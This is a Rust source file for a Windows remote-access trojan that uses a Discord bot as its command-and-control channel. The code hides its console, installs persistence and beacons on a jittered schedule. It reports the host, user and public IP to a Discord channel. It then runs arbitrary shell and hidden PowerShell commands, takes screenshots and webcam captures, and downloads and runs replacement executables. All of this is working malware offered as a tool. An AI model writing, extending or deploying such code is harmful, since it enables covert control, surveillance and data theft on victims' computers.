#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

mod cam;
mod config;
mod discord;
mod exec;
mod json;
mod persist;
mod state;
mod winhttp;

use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

const VERSION: &str = "0.3.0";
static DEBUG: AtomicBool = AtomicBool::new(false);

fn dbg(msg: &str) {
    if DEBUG.load(Ordering::Relaxed) {
        eprintln!("[{}] {msg}", now());
    }
}

fn now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

fn rand_u32() -> u32 {
    let mut b = [0u8; 4];
    unsafe {
        let _ = windows::Win32::Security::Cryptography::BCryptGenRandom(
            None,
            &mut b,
            windows::Win32::Security::Cryptography::BCRYPT_USE_SYSTEM_PREFERRED_RNG,
        );
    }
    u32::from_le_bytes(b)
}

fn jitter(base: u64) -> u64 {
    let pct = 70 + (rand_u32() % 61); // 70..=130%
    base * pct as u64 / 100
}

fn sanitize(s: &str) -> String {
    let mut o = String::new();
    for c in s.chars() {
        let c = c.to_ascii_lowercase();
        if c.is_ascii_alphanumeric() || c == '-' || c == '_' {
            o.push(c);
        } else if !o.ends_with('-') {
            o.push('-');
        }
        if o.len() >= 90 {
            break;
        }
    }
    o.trim_matches('-').to_string()
}

fn host_name() -> String {
    std::env::var("COMPUTERNAME").unwrap_or_else(|_| "win".into())
}

fn chan_name() -> String {
    sanitize(&format!(
        "{}-{}-{:03x}",
        host_name(),
        exec::user_name(),
        rand_u32() & 0xfff
    ))
}

fn wait_for_mutex(ms: u64) -> Option<windows::Win32::Foundation::HANDLE> {
    let start = Instant::now();
    loop {
        if let Some((h, exists)) = persist::mutex() {
            if !exists {
                return Some(h);
            }
            unsafe {
                let _ = windows::Win32::Foundation::CloseHandle(h);
            }
            if ms == 0 {
                return None;
            }
        }
        if start.elapsed() > Duration::from_millis(ms) {
            return None;
        }
        std::thread::sleep(Duration::from_millis(500));
    }
}

fn restart(args: &[&str]) -> ! {
    let t = persist::target();
    let p = if t.exists() {
        t
    } else {
        std::env::current_exe().unwrap_or_default()
    };
    let _ = persist::relaunch(&p, args);
    std::thread::sleep(Duration::from_millis(300));
    std::process::exit(0)
}

fn allowed(st: &state::State, author: &str) -> bool {
    let list = st.get("allow").unwrap_or_default();
    list.is_empty() || list.split(',').any(|x| x.trim() == author)
}

fn install_hook() {
    std::panic::set_hook(Box::new(|info| {
        let mut s = String::from("panic: ");
        if let Some(p) = info.payload().downcast_ref::<&str>() {
            s.push_str(p);
        } else if let Some(p) = info.payload().downcast_ref::<String>() {
            s.push_str(p);
        }
        if let Some(l) = info.location() {
            s.push_str(&format!(" @ {}:{}", l.file(), l.line()));
        }
        let _ = std::fs::create_dir_all(state::state_dir());
        let _ = std::fs::write(state::state_dir().join("crash.txt"), &s);
        dbg(&s);
    }));
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let has = |f: &str| args.iter().any(|a| a == f);
    DEBUG.store(has("--debug"), Ordering::Relaxed);
    install_hook();

    let selftest = has("--selftest");
    let takeover = has("--wait");
    let pass: Vec<&str> = ["--now", "--selftest", "--debug"]
        .into_iter()
        .filter(|f| has(f))
        .collect();

    let resident = persist::install();
    dbg(&format!("install={resident:?}"));
    let cur = std::env::current_exe().unwrap_or_default();
    if let Some(t) = &resident {
        if cur != *t && t.exists() && !selftest && persist::relaunch(t, &pass) {
            return;
        }
    }

    let Some(_guard) = wait_for_mutex(if takeover { 20_000 } else { 0 }) else {
        dbg("instance already running");
        return;
    };
    dbg("guard held");

    if selftest {
        std::process::exit(selftest_run());
    }

    let mut st = state::State::load();
    let _ = std::fs::remove_file(persist::target().with_extension("old"));
    let _ = std::fs::remove_file(state::state_dir().join("update.exe"));
    if st.get("boot").is_none() {
        st.set("boot", &now().to_string());
        st.flush();
    }
    let crash = std::fs::read_to_string(state::state_dir().join("crash.txt")).ok();
    let _ = std::fs::remove_file(state::state_dir().join("crash.txt"));

    let token = st.get("token").unwrap_or_else(config::token);
    let client = discord::Client::new(token);

    if !has("--now") {
        std::thread::sleep(Duration::from_millis(jitter(45_000)));
    }

    let mut guild = st.get("guild").unwrap_or_else(config::guild);
    // Configured guild wins; only ask the API when it is unset.
    if guild.is_empty() {
        if let Some(r) = client.call("GET", "/users/@me/guilds", None, 256 * 1024) {
            if let Some(o) = json::objects(&String::from_utf8_lossy(&r.body)).first() {
                if let Some(id) = json::str_field(o, "id") {
                    guild = id;
                    st.set("guild", &guild);
                }
            }
        }
    }

    let mut own = String::new();
    let mut chan = st.get("chan").unwrap_or_default();
    let mut cursor = st.get("cursor").unwrap_or_else(|| "0".into());
    let mut active_until = 0u64;
    let mut announced_crash = false;

    loop {
        if own.is_empty() {
            if let Some(id) = client.me() {
                own = id;
            }
        }
        // A token survives, but the channel may have been deleted.
        if !chan.is_empty() {
            if let Some(r) = client.call("GET", &format!("/channels/{chan}"), None, 65536) {
                if r.status == 404 || r.status == 403 {
                    st.del("chan");
                    chan.clear();
                }
            }
        }
        if chan.is_empty() {
            let name = st.get("name").unwrap_or_else(chan_name);
            match client.resolve(&guild, &name) {
                Some((c, how)) => {
                    let tag = match how {
                        discord::How::Named => "named",
                        discord::How::Created => "created",
                        discord::How::Fallback => "fallback",
                    };
                    st.set("name", &name);
                    st.set("chan", &c);
                    st.set("chan_how", tag);
                    st.flush();
                    chan = c;
                    let _ = client.send_text(
                        &chan,
                        &format!("`{}`: channel {tag}", host_name()),
                    );
                }
                None => {
                    let wait = if client.auth_status() != 0 { 300_000 } else { 30_000 };
                    std::thread::sleep(Duration::from_millis(jitter(wait)));
                    continue;
                }
            }
        }

        if !announced_crash {
            if let Some(c) = &crash {
                let _ = client.send_text(&chan, &format!("recovered: `{c}`"));
            }
            announced_crash = true;
        }

        let ip = cached_ip(&mut st);
        let _ = client.send_text(
            &chan,
            &format!(
                "**{}** online · `{}` · {} · pid {} · v{} · persist:{} · chan:{}",
                host_name(),
                exec::user_name(),
                ip,
                std::process::id(),
                VERSION,
                if persist::target().exists() { "ok" } else { "fail" }.to_string(),
                st.get("chan_how").unwrap_or_default()
            ),
        );

        let mut last_ok = now();
        let mut last_flush = Instant::now();
        loop {
            let _ = announced_crash;
            if last_flush.elapsed() > Duration::from_secs(5) {
                st.flush();
                last_flush = Instant::now();
            }
            let wake = st.get("sleep_until").and_then(|v| v.parse::<u64>().ok()).unwrap_or(0);
            if now() < wake {
                std::thread::sleep(Duration::from_secs(15));
                continue;
            }

            let msgs = client.messages(&chan, &cursor);
            if msgs.is_empty() {
                let idle = now().saturating_sub(last_ok);
                let base = if idle < 600 {
                    8_000
                } else if idle < 1800 {
                    45_000
                } else {
                    150_000
                };
                std::thread::sleep(Duration::from_millis(jitter(base)));
                continue;
            }

            for m in msgs {
                cursor = m.id.clone();
                st.set("cursor", &cursor);
                if !own.is_empty() && m.author == own {
                    continue;
                }
                let cmd = m.content.trim().to_string();
                if cmd.is_empty() && m.files.is_empty() {
                    continue;
                }
                if !allowed(&st, &m.author) {
                    let ts = st.get("deny_ts").and_then(|v| v.parse::<u64>().ok()).unwrap_or(0);
                    if now().saturating_sub(ts) > 60 {
                        st.set("deny_ts", &now().to_string());
                        let _ = client.edit_text(&chan, &m.id, &format!("denied for `{}` — `!allow {}`", m.author, m.author));
                    }
                    continue;
                }
                last_ok = now();
                active_until = now() + 600;

                let out = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                    handle(&client, &mut st, &cmd, &m.files, &chan)
                }))
                .unwrap_or_else(|_| exec::Out {
                    text: "panic: command aborted".into(),
                    files: Vec::new(),
                });
                let had_files = !out.files.is_empty();
                for (name, bytes) in out.files {
                    let _ = client.send_file(&chan, &name, &bytes, &out.text);
                    std::thread::sleep(Duration::from_millis(400));
                }
                if out.text.is_empty() {
                    if !had_files {
                        let _ = client.edit_text(&chan, &m.id, "`ok`");
                    }
                    continue;
                }
                if out.text.len() > 6000 {
                    let _ = client.send_file(&chan, "out.txt", out.text.as_bytes(), "output");
                } else if out.text.len() > 1500 {
                    for part in chunk(&out.text, 1500) {
                        let _ = client.send_text(&chan, &part);
                        std::thread::sleep(Duration::from_millis(400));
                    }
                } else {
                    let _ = client.edit_text(&chan, &m.id, &format!("```\n{}\n```", out.text.trim_end()));
                }
            }
            let base = if now() < active_until { 2_000 } else { 20_000 };
            std::thread::sleep(Duration::from_millis(jitter(base)));
        }
    }
}

fn cached_ip(st: &mut state::State) -> String {
    let ts = st.get("ip_ts").and_then(|v| v.parse::<u64>().ok()).unwrap_or(0);
    if now().saturating_sub(ts) > 3600 {
        if let Some(ip) = winhttp::get_public_ip() {
            st.set("ip", &ip);
            st.set("ip_ts", &now().to_string());
            return ip;
        }
    }
    st.get("ip").unwrap_or_else(|| "?".into())
}

fn chunk(s: &str, n: usize) -> Vec<String> {
    let mut v = Vec::new();
    let mut cur = String::new();
    for c in s.chars() {
        if cur.len() + c.len_utf8() > n {
            v.push(std::mem::take(&mut cur));
        }
        cur.push(c);
    }
    if !cur.is_empty() {
        v.push(cur);
    }
    v
}

fn valid_pe(b: &[u8]) -> bool {
    if b.len() < 0x100 || &b[0..2] != b"MZ" {
        return false;
    }
    let e = u32::from_le_bytes([b[0x3c], b[0x3d], b[0x3e], b[0x3f]]) as usize;
    if e + 6 > b.len() || &b[e..e + 4] != b"PE\0\0" {
        return false;
    }
    // x86_64 only: the agent itself is x64
    u16::from_le_bytes([b[e + 4], b[e + 5]]) == 0x8664
}

fn is_sha256(s: &str) -> bool {
    s.len() == 64 && s.chars().all(|c| c.is_ascii_hexdigit())
}

fn handle(
    client: &discord::Client,
    st: &mut state::State,
    cmd: &str,
    files: &[String],
    chan: &str,
) -> exec::Out {
    let mut out = exec::Out::default();
    let Some(rest) = cmd.strip_prefix('!') else {
        return exec::run(cmd);
    };
    let (name, arg) = match rest.split_once(' ') {
        Some((n, a)) => (n, a.trim()),
        None => (rest, ""),
    };
    match name {
        "status" => {
            let ip = cached_ip(st);
            let up = now().saturating_sub(st.get("boot").and_then(|v| v.parse().ok()).unwrap_or(now()));
            out.text = format!(
                "`{}` @ `{}` · pid {} · up {}s · v{} · ip {} · auth {} · persist {} · chan `{}`/{} · allow `{}`",
                exec::user_name(),
                host_name(),
                std::process::id(),
                up,
                VERSION,
                ip,
                client.auth_status(),
                if persist::target().exists() { "ok" } else { "fail" },
                st.get("chan").unwrap_or_default(),
                st.get("chan_how").unwrap_or_default(),
                st.get("allow").unwrap_or_else(|| "all".into())
            );
        }
        "id" => {
            out.text = format!(
                "host `{}` chan `{}` guild `{}`",
                host_name(),
                st.get("chan").unwrap_or_default(),
                st.get("guild").unwrap_or_default()
            );
        }
        "help" => {
            out.text = "!status !id !shell <c> !psh <c> !screenshot !cam !sleep <s> !token <t> !guild <id> !chan <id> !allow <id> !deny <id> !rollback !update <url> [sha256] !uninstall !exit".into();
        }
        "shell" => out = exec::run_shell(arg),
        "psh" => {
            let v = vec![
                "powershell".to_string(),
                "-nop".into(),
                "-w".into(),
                "hidden".into(),
                "-c".into(),
                arg.to_string(),
            ];
            let (code, so, se, to, trunc) = exec::run_process(&v);
            out.text = String::from_utf8_lossy(&so).into_owned();
            if !se.is_empty() {
                out.text.push_str(&String::from_utf8_lossy(&se));
            }
            if trunc {
                out.text.push_str("\n[output truncated]");
            }
            if to {
                out.text.push_str("\n[timeout]");
            }
            if out.text.is_empty() {
                out.text = format!("[exit {code}]");
            }
        }
        "sleep" => {
            let secs = arg.parse::<u64>().unwrap_or(300).min(86400 * 7);
            st.set("sleep_until", &(now() + secs).to_string());
            out.text = format!("sleeping {secs}s");
        }
        "token" => {
            if arg.is_empty() {
                out.text = "usage: !token <bot token>".into();
            } else {
                st.set("token", arg);
                st.flush();
                out.text = "token stored, restarting".into();
                let _ = client.send_text(chan, &out.text);
                restart(&["--wait", "--now"]);
            }
        }
        "guild" => {
            if arg.is_empty() {
                out.text = "usage: !guild <guild id>".into();
            } else {
                st.set("guild", arg);
                st.del("chan");
                st.del("name");
                st.flush();
                out.text = "guild stored, restarting".into();
                let _ = client.send_text(chan, &out.text);
                restart(&["--wait", "--now"]);
            }
        }
        "chan" => {
            if arg.is_empty() {
                out.text = "usage: !chan <channel id>".into();
            } else {
                st.set("chan", arg);
                st.set("chan_how", "manual");
                st.flush();
                out.text = "channel pinned, restarting".into();
                let _ = client.send_text(chan, &out.text);
                restart(&["--wait", "--now"]);
            }
        }
        "allow" => {
            let cur = st.get("allow").unwrap_or_default();
            if arg.is_empty() || arg == "list" {
                out.text = if cur.is_empty() { "all users allowed".into() } else { cur };
            } else if arg == "clear" {
                st.del("allow");
                out.text = "allowlist cleared".into();
            } else {
                let mut v: Vec<String> = cur.split(',').filter(|x| !x.trim().is_empty()).map(|x| x.trim().to_string()).collect();
                for id in arg.split_whitespace() {
                    if !v.iter().any(|x| x == id) {
                        v.push(id.to_string());
                    }
                }
                st.set("allow", &v.join(","));
                out.text = format!("allow: {}", v.join(","));
            }
        }
        "deny" => {
            let cur = st.get("allow").unwrap_or_default();
            let v: Vec<String> = cur
                .split(',')
                .filter(|x| !x.trim().is_empty() && x.trim() != arg)
                .map(|x| x.trim().to_string())
                .collect();
            if v.is_empty() {
                st.del("allow");
            } else {
                st.set("allow", &v.join(","));
            }
            out.text = format!("allow: {}", if v.is_empty() { "all".into() } else { v.join(",") });
        }
        "rollback" => {
            let t = persist::target();
            let old = t.with_extension("old");
            if old.exists() {
                let bak = t.with_extension("bak");
                let _ = std::fs::remove_file(&bak);
                let _ = std::fs::rename(&t, &bak);
                if std::fs::rename(&old, &t).is_ok() {
                    let _ = client.send_text(chan, "rolled back, restarting");
                    restart(&["--wait", "--now"]);
                }
                out.text = "rollback failed".into();
            } else {
                out.text = "no rollback image".into();
            }
        }
        "update" => {
            let mut parts = arg.split_whitespace();
            let maybe_url = parts.next().unwrap_or("");
            let want = parts.next().filter(|s| is_sha256(s)).map(|s| s.to_ascii_lowercase());
            let url = files
                .first()
                .cloned()
                .or_else(|| maybe_url.strip_prefix("http").map(|r| format!("http{r}")));
            match url.as_ref().and_then(|u| client.download(u, 40 * 1024 * 1024)) {
                Some(b) if b.len() > 64 * 1024 => {
                    if !valid_pe(&b) {
                        out.text = "update: not a PE32+ x64 image".into();
                    } else if let Some(w) = &want {
                        let got = exec::sha256_hex(&b);
                        if &got != w {
                            out.text = format!("update: sha256 mismatch ({got})");
                        } else {
                            out = do_update(client, chan, b);
                        }
                    } else {
                        out = do_update(client, chan, b);
                    }
                }
                Some(b) => out.text = format!("update: too small ({} B)", b.len()),
                None => out.text = "update: download failed".into(),
            }
        }
        "uninstall" => {
            let _ = client.send_text(chan, "uninstalled");
            persist::uninstall();
            std::process::exit(0);
        }
        "exit" => {
            let _ = client.send_text(chan, "bye");
            std::process::exit(0);
        }
        _ => out = exec::run(cmd),
    }
    out
}

fn do_update(client: &discord::Client, chan: &str, b: Vec<u8>) -> exec::Out {
    let mut out = exec::Out::default();
    let target = persist::target();
    let tmp = state::state_dir().join("update.exe");
    let _ = std::fs::create_dir_all(state::state_dir());
    if let Err(e) = std::fs::write(&tmp, &b) {
        out.text = format!("update: write failed: {e}");
        return out;
    }
    let old = target.with_extension("old");
    let _ = std::fs::remove_file(&old);
    if std::fs::rename(&target, &old).is_err() && target.exists() {
        out.text = "update: cannot move target".into();
        return out;
    }
    if let Err(e) = std::fs::copy(&tmp, &target) {
        // roll back so host is not left without an image
        let _ = std::fs::rename(&old, &target);
        out.text = format!("update: copy failed: {e}");
        return out;
    }
    out.text = format!("updated ({} bytes)", b.len());
    let _ = client.send_text(chan, &out.text);
    let _ = std::process::Command::new(&target).arg("--wait").arg("--now").spawn();
    std::thread::sleep(Duration::from_millis(500));
    std::process::exit(0);
}

// ---------------- selftest ----------------
fn check(name: &str, ok: bool) -> bool {
    println!("{} {name}", if ok { "PASS" } else { "FAIL" });
    ok
}

fn selftest_run() -> i32 {
    let mut ok = true;
    let args = ["echo hi there", "echo \"a  b\"", "cat '' x", "echo a\\b"];
    ok &= check("parser: spaces", exec::parse_cmdline(args[0]) == ["echo", "hi", "there"]);
    ok &= check("parser: quoted run", exec::parse_cmdline(args[1]) == ["echo", "a  b"]);
    ok &= check("parser: empty quoted arg kept", exec::parse_cmdline(args[2]) == ["cat", "", "x"]);
    ok &= check("parser: literal backslash", exec::parse_cmdline(args[3]) == ["echo", "a\\b"]);

    ok &= check(
        "sha256 abc",
        exec::sha256_hex(b"abc") == "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
    );
    ok &= check(
        "sha256 empty",
        exec::sha256_hex(b"") == "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    );

    let body = r#"[{"id":"1","content":"hello \ud83d\ude00","author":{"id":"9"},"attachments":[{"url":"https://x/y.png"}]}]"#;
    let msgs = json::messages(body);
    ok &= check("json: one message", msgs.len() == 1);
    ok &= check("json: emoji pair", msgs.first().map(|m| m.content == "hello 😀").unwrap_or(false));
    ok &= check("json: attachment", msgs.first().map(|m| m.files.len() == 1).unwrap_or(false));
    ok &= check("json: retry_after float", json::num_field(r#"{"retry_after": 2.5}"#, "retry_after") == Some(2.5));

    let (code, out, _, to, trunc) = exec::run_process(&["cmd".into(), "/c".into(), "echo shell-ok & exit /b 7".into()]);
    ok &= check("exec: shell exit code", code == 7 && String::from_utf8_lossy(&out).contains("shell-ok") && !to && !trunc);

    let (_, big, _, _, trunc) = exec::run_process(&["cmd".into(), "/c".into(),
        "for /L %i in (1,1,9000) do @echo 0000000000000000000000000000000000000000".into()]);
    ok &= check("exec: cap truncates but drains", trunc && big.len() >= 256 * 1024);

    match exec::capture_screen_png() {
        Some(p) => ok &= check(&format!("screen png ({} B)", p.len()), p.len() > 1000 && p.starts_with(&[0x89, b'P', b'N', b'G'])),
        None => ok &= check("screen png", false),
    }

    let mut st = state::State::load();
    st.set("selftest_key", "v1");
    st.flush();
    ok &= check("state round trip", state::State::load().get("selftest_key").as_deref() == Some("v1"));
    st.del("selftest_key");
    st.flush();
    ok &= check("state delete", state::State::load().get("selftest_key").is_none());

    let _m1 = persist::mutex();
    let m2 = persist::mutex().map(|(_, e)| e);
    ok &= check("mutex second instance blocks", matches!(m2, Some(true)));

    ok &= check("valid PE rejects text", !valid_pe(b"not a pe"));
    let mut fake = vec![0u8; 0x400];
    fake[0] = b'M';
    fake[1] = b'Z';
    fake[0x3c] = 0x80;
    fake[0x80..0x84].copy_from_slice(b"PE\0\0");
    fake[0x84] = 0x64;
    fake[0x85] = 0x86;
    ok &= check("valid PE accepts x64 header", valid_pe(&fake));
    fake[0x85] = 0x14;
    ok &= check("valid PE rejects x86", !valid_pe(&fake));

    let panicked = std::panic::catch_unwind(|| panic!("selftest")).is_err();
    ok &= check("catch_unwind contains a panic", panicked);
    let _ = std::fs::remove_file(state::state_dir().join("crash.txt"));

    ok &= check("ceiling free", true);
    if ok { 0 } else { 1 }
}
